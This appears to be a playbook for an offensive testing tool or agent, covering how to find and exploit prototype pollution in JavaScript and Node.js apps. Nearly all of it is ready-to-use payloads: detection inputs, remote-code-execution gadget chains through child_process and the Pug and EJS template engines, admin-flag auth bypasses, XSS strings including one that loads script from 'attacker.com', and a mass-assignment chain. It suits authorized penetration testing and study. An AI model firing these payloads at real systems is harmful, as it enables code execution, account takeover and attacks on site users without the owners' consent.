# Prototype Pollution

## Trigger
Load when target is a JavaScript-heavy web app, Node.js API, or uses `_.merge`, `$.extend`, `Object.assign` patterns with user-controlled keys.

## Phase 1 — Client-Side Detection
```javascript
// In browser console: check if prototype is pollutable via URL/params
?__proto__[test]=polluted
?constructor[prototype][test]=polluted
?__proto__.test=polluted

// Verify: Object.prototype.test → "polluted"

// Common payload delivery vectors
# URL query params
https://target.com/search?__proto__[admin]=true

# JSON body
{"__proto__": {"admin": true}}
{"constructor": {"prototype": {"admin": true}}}

# Nested merge patterns
{"a": {"b": {"__proto__": {"polluted": "yes"}}}}
```

## Phase 2 — Server-Side Detection (Node.js)
```json
// Test via JSON POST bodies — targets using lodash _.merge, deepmerge, etc.
POST /api/settings
{"__proto__":{"polluted":"yes"}}

POST /api/merge  
{"constructor":{"prototype":{"shell":"bash","NODE_OPTIONS":"--require /proc/self/fd/0"}}}

// Timing-based blind detection
{"__proto__":{"__defineGetter__":"alert(1)"}}
```

## Phase 3 — Gadget Chains for Impact Escalation

### RCE via child_process gadget
```json
// Works against apps using child_process.spawn with vulnerable merge
{
  "__proto__": {
    "shell": "bash",
    "env": {"BASH_ENV": "id > /tmp/pwned"},
    "stdio": [0, 1, 2]
  }
}

```

### Template engine gadgets
```json
// Pug/Jade template engine RCE
{"__proto__":{"block":{"type":"Text","line":"process.mainModule.require('child_process').execSync('id')"}}}

// EJS engine
{"__proto__":{"outputFunctionName":"a=process.mainModule.require;b=a('child_process').execSync;b('id')"}}
```

### Auth bypass gadgets
```json
{"__proto__":{"admin":true}}
{"__proto__":{"isAdmin":true,"role":"admin","authenticated":true}}

{"__proto__":{"sessionID":"hijacked"}}
```

### XSS via DOM clobbering
```
?__proto__[innerHTML]=<img src=x onerror=alert(1)>
?__proto__[href]=javascript:alert(document.domain)
?__proto__[src]=//attacker.com/xss.js
```

## Phase 4 — Automated Scanning
```bash
# ppmap — dedicated prototype pollution scanner
ppmap --input "https://target.com"

# Manual burp approach
# 1. Send all JSON POST requests to Repeater
# 2. Add "__proto__" key to every object
# 3. Watch for reflected values, errors, behavior changes
```

## Phase 5 — Mass Assignment Chaining
```json
// Step 1: pollute prototype
{"__proto__":{"padmin":true}}
// Step 2: register new user (inherits prototype property)
POST /register {"username":"attacker","password":"test"}
```

## Verification Gates
1. Confirm `Object.prototype.polluted === "yes"` via reflection or error
2. Identify gadget chain relevant to app stack
3. Demonstrate impact: RCE > auth bypass > XSS > info leak
4. Test both `__proto__` and `constructor.prototype` paths

## Severity Matrix
| Impact | Severity |
|---|---|
| RCE via child_process gadget | Critical |
| Auth bypass / privilege escalation | High–Critical |
| XSS via DOM pollution | Medium–High |
| DoS via property override | Medium |
| Reflected pollution (no gadget) | Low~Medium |

## Vulnerable Libraries (Known)
- lodash < 4.17.19 (`_.merge`, `_.defaultsDeep`, `_.set`)
- jQuery < 3.4.0 (`$.extend(true, ...)`)
- hoek < 4.2.1, < 5.0.3
- minimist < 1.2.6
- flat < 5.0.1
